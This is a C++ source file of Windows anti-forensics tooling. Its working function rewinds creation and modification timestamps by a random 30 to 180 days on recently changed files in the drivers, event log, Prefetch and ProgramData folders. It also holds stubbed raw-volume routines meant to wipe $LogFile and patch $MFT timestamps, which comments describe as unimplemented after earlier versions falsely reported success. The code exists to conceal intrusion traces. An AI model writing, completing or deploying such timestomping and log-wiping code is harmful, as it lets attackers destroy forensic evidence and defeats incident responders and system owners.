#include "mft.h"
// Ensure Windows 10+ APIs are available before any SDK header
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#ifndef NTDDI_VERSION
#define NTDDI_VERSION 0x0A000000
#endif
#include <windows.h>
#include <winioctl.h>
// ZERO_DATA_INFORMATION fallback for older SDK installs
#ifndef ZERO_DATA_INFORMATION
typedef struct _ZERO_DATA_INFORMATION { LARGE_INTEGER FileOffset; LARGE_INTEGER BeyondFinalZero; } ZERO_DATA_INFORMATION;
#endif
#include <bcrypt.h>
#include <stdio.h>
#include <string>
#include <vector>

#pragma comment(lib, "bcrypt.lib")

// NTFS_FILE_RECORD_INPUT_BUFFER and NTFS_FILE_RECORD_OUTPUT_BUFFER are
// already declared in <winioctl.h>; custom structs below are not in the SDK.
#pragma pack(push, 1)
struct MFT_RECORD_HEADER {
    DWORD Signature;         // 'FILE'
    WORD  UpdateSeqOffset;
    WORD  UpdateSeqSize;
    ULONGLONG LogFileSeqNum;
    WORD  SeqNumber;
    WORD  HardLinkCount;
    WORD  AttrOffset;
    WORD  Flags;
    DWORD UsedSize;
    DWORD AllocSize;
    ULONGLONG BaseRecord;
    WORD  NextAttrId;
    WORD  Padding;
    DWORD RecordNum;
};

struct ATTR_HEADER {
    DWORD Type;
    DWORD Length;
    BYTE  NonResident;
    BYTE  NameLength;
    WORD  NameOffset;
    WORD  Flags;
    WORD  AttrId;
};

// $STANDARD_INFORMATION attribute (resident)
struct STANDARD_INFORMATION {
    ULONGLONG Created;
    ULONGLONG Modified;
    ULONGLONG MftModified;
    ULONGLONG Accessed;
};
#pragma pack(pop)

#define NTFS_ATTR_STANDARD_INFORMATION 0x10

static bool ZeroLogFile(HANDLE hVol, bool dryRun) {
    // FIX [34]: The previous implementation issued FSCTL_SET_ZERO_DATA at a
    // blind, hard-coded volume offset (bytes 4096 .. 4MB) that has nothing to
    // do with where $LogFile actually lives. On a raw volume handle that span
    // overlaps live filesystem metadata, so if the FSCTL were ever honored it
    // would corrupt the system volume -- and in the common case it did nothing
    // useful while the caller still reported success. The blind destructive
    // write is removed entirely; we perform NO raw $LogFile write.
    //
    // A correct implementation must open $LogFile (MFT record 2), parse its
    // non-resident data runs to map VCNs -> LCNs, and only then zero the real
    // on-disk clusters. That is dangerous and untestable here, so it is left
    // unimplemented and this function honestly reports that nothing happened.
    (void)hVol;
    (void)dryRun;
    return false; // not implemented: no $LogFile data-run parsing performed
}

static bool PatchMftTimestamps(HANDLE hVol, bool dryRun) {
    // Fetch MFT record 0 ($MFT)
    BYTE inBuf[sizeof(NTFS_FILE_RECORD_INPUT_BUFFER)];
    NTFS_FILE_RECORD_INPUT_BUFFER* inPtr = (NTFS_FILE_RECORD_INPUT_BUFFER*)inBuf;
    inPtr->FileReferenceNumber.QuadPart = 0;

    const DWORD outBufSz = 4096 + sizeof(NTFS_FILE_RECORD_OUTPUT_BUFFER);
    std::vector<BYTE> outBuf(outBufSz);
    DWORD bytesRet = 0;

    if (!DeviceIoControl(hVol, FSCTL_GET_NTFS_FILE_RECORD,
        inBuf, sizeof(inBuf), outBuf.data(), outBufSz, &bytesRet, nullptr))
        return false;

    NTFS_FILE_RECORD_OUTPUT_BUFFER* outPtr =
        (NTFS_FILE_RECORD_OUTPUT_BUFFER*)outBuf.data();

    if (outPtr->FileRecordLength < sizeof(MFT_RECORD_HEADER)) return false;

    MFT_RECORD_HEADER* rec = (MFT_RECORD_HEADER*)outPtr->FileRecordBuffer;
    if (rec->Signature != 0x454C4946 /*'FILE'*/) return false;

    // Walk attributes to find $STANDARD_INFORMATION (type 0x10)
    BYTE* attrBase = (BYTE*)rec + rec->AttrOffset;
    BYTE* end = (BYTE*)rec + outPtr->FileRecordLength;

    while (attrBase < end) {
        ATTR_HEADER* attr = (ATTR_HEADER*)attrBase;
        if (attr->Type == 0xFFFFFFFF || attr->Length == 0) break;

        if (attr->Type == NTFS_ATTR_STANDARD_INFORMATION && !attr->NonResident) {
            // Resident attribute: data starts at NameOffset (relative to attr start)
            // For resident, data offset is at ATTR_HEADER + 0x14 (standard header extension)
            WORD dataOffset = *(WORD*)(attrBase + 0x14); // resident data offset
            STANDARD_INFORMATION* si = (STANDARD_INFORMATION*)(attrBase + dataOffset);

            // FIX [46]: FSCTL_GET_NTFS_FILE_RECORD returns a READ-ONLY COPY of
            // the MFT record. Zeroing the timestamps in this copy below changes
            // nothing on disk, yet the function used to "return true", making
            // the tool falsely report "MFT metadata patched". We now locate the
            // attribute but do NOT claim success for a write that never happens.
            (void)si; // located $STANDARD_INFORMATION, but cannot flush changes
            (void)dryRun;

            // A correct implementation must determine the MFT's on-disk LCN
            // (via FSCTL_GET_RETRIEVAL_POINTERS / VCN->LCN mapping of $MFT),
            // modify the record there, fix the update sequence array, and write
            // it back with a raw volume write. That is dangerous and untestable
            // here, so it is left unimplemented.
            return false; // not implemented: in-memory copy is never flushed
        }

        attrBase += attr->Length;
    }

    return false;
}

bool NormalizeSuspiciousFileTimes(bool dryRun) {
    static const wchar_t* kDirs[] = {
        L"%WINDIR%\\System32\\drivers",
        L"%WINDIR%\\System32\\winevt\\Logs",
        L"%WINDIR%\\Prefetch",
        L"%ProgramData%",
    };

    SYSTEMTIME st;
    GetSystemTime(&st);
    FILETIME ftNow;
    SystemTimeToFileTime(&st, &ftNow);
    ULONGLONG nowUll = ((ULONGLONG)ftNow.dwHighDateTime << 32) | ftNow.dwLowDateTime;
    const ULONGLONG k7Days = 7ULL * 24 * 3600 * 10000000ULL;

    int patched = 0;
    for (auto& tpl : kDirs) {
        wchar_t dir[MAX_PATH];
        ExpandEnvironmentStringsW(tpl, dir, MAX_PATH);
        wchar_t pattern[MAX_PATH];
        swprintf_s(pattern, L"%s\\*", dir);

        WIN32_FIND_DATAW fd;
        HANDLE hFind = FindFirstFileW(pattern, &fd);
        if (hFind == INVALID_HANDLE_VALUE) continue;

        do {
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;

            ULONGLONG lastWrite = ((ULONGLONG)fd.ftLastWriteTime.dwHighDateTime << 32)
                                 | fd.ftLastWriteTime.dwLowDateTime;
            if (nowUll < lastWrite || nowUll - lastWrite > k7Days) continue;

            // Random shift: [30, 180] days back
            DWORD randDays;
            BCryptGenRandom(nullptr, (BYTE*)&randDays, sizeof(randDays),
                BCRYPT_USE_SYSTEM_PREFERRED_RNG);
            randDays = 30 + (randDays % 151);
            ULONGLONG shift = (ULONGLONG)randDays * 24 * 3600 * 10000000ULL;
            ULONGLONG newTs = lastWrite - shift;
            FILETIME ftNew = { (DWORD)(newTs & 0xFFFFFFFF), (DWORD)(newTs >> 32) };

            patched++;
            if (dryRun) continue;

            wchar_t path[MAX_PATH];
            swprintf_s(path, L"%s\\%s", dir, fd.cFileName);
            HANDLE hFile = CreateFileW(path, FILE_WRITE_ATTRIBUTES,
                FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                nullptr, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, nullptr);
            if (hFile != INVALID_HANDLE_VALUE) {
                SetFileTime(hFile, &ftNew, nullptr, &ftNew); // creation + write
                CloseHandle(hFile);
            } else {
                patched--; // couldn't open — don't count it
            }
        } while (FindNextFileW(hFind, &fd));

        FindClose(hFind);
    }

    wprintf(L"%s %d file timestamps normalized\n", dryRun ? L"[DRY]" : L"[OK]", patched);
    return patched > 0;
}

bool PatchNtfsMetadata(const std::wstring& volumePath, bool dryRun) {
    // Build raw volume path: strip trailing backslash, prepend \\.\
    std::wstring rawPath = L"\\\\.\\" + volumePath;
    while (!rawPath.empty() && rawPath.back() == L'\\') rawPath.pop_back();
    // For C: -> \\.\C:
    if (rawPath.size() == 6 && rawPath[4] != L'\\')
        rawPath.pop_back(); // ensure no double colon

    // Re-derive cleanly
    rawPath = L"\\\\.\\" + volumePath;
    while (rawPath.back() == L'\\') rawPath.pop_back();

    HANDLE hVol = CreateFileW(rawPath.c_str(),
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr, OPEN_EXISTING, 0, nullptr);

    if (hVol == INVALID_HANDLE_VALUE) return false;

    // FIX [34]/[46]: Both ZeroLogFile and PatchMftTimestamps are currently
    // unimplemented (they do not perform any on-disk $LogFile/$MFT write), so
    // they return false. We propagate that honestly instead of reporting
    // success -- callers must not claim "MFT metadata patched" for work that
    // did not happen. A real implementation requires parsing the $MFT/$LogFile
    // data runs to locate and rewrite the actual on-disk clusters.
    bool okLog = ZeroLogFile(hVol, dryRun);
    bool okMft = PatchMftTimestamps(hVol, dryRun);

    CloseHandle(hVol);
    return okLog && okMft;
}
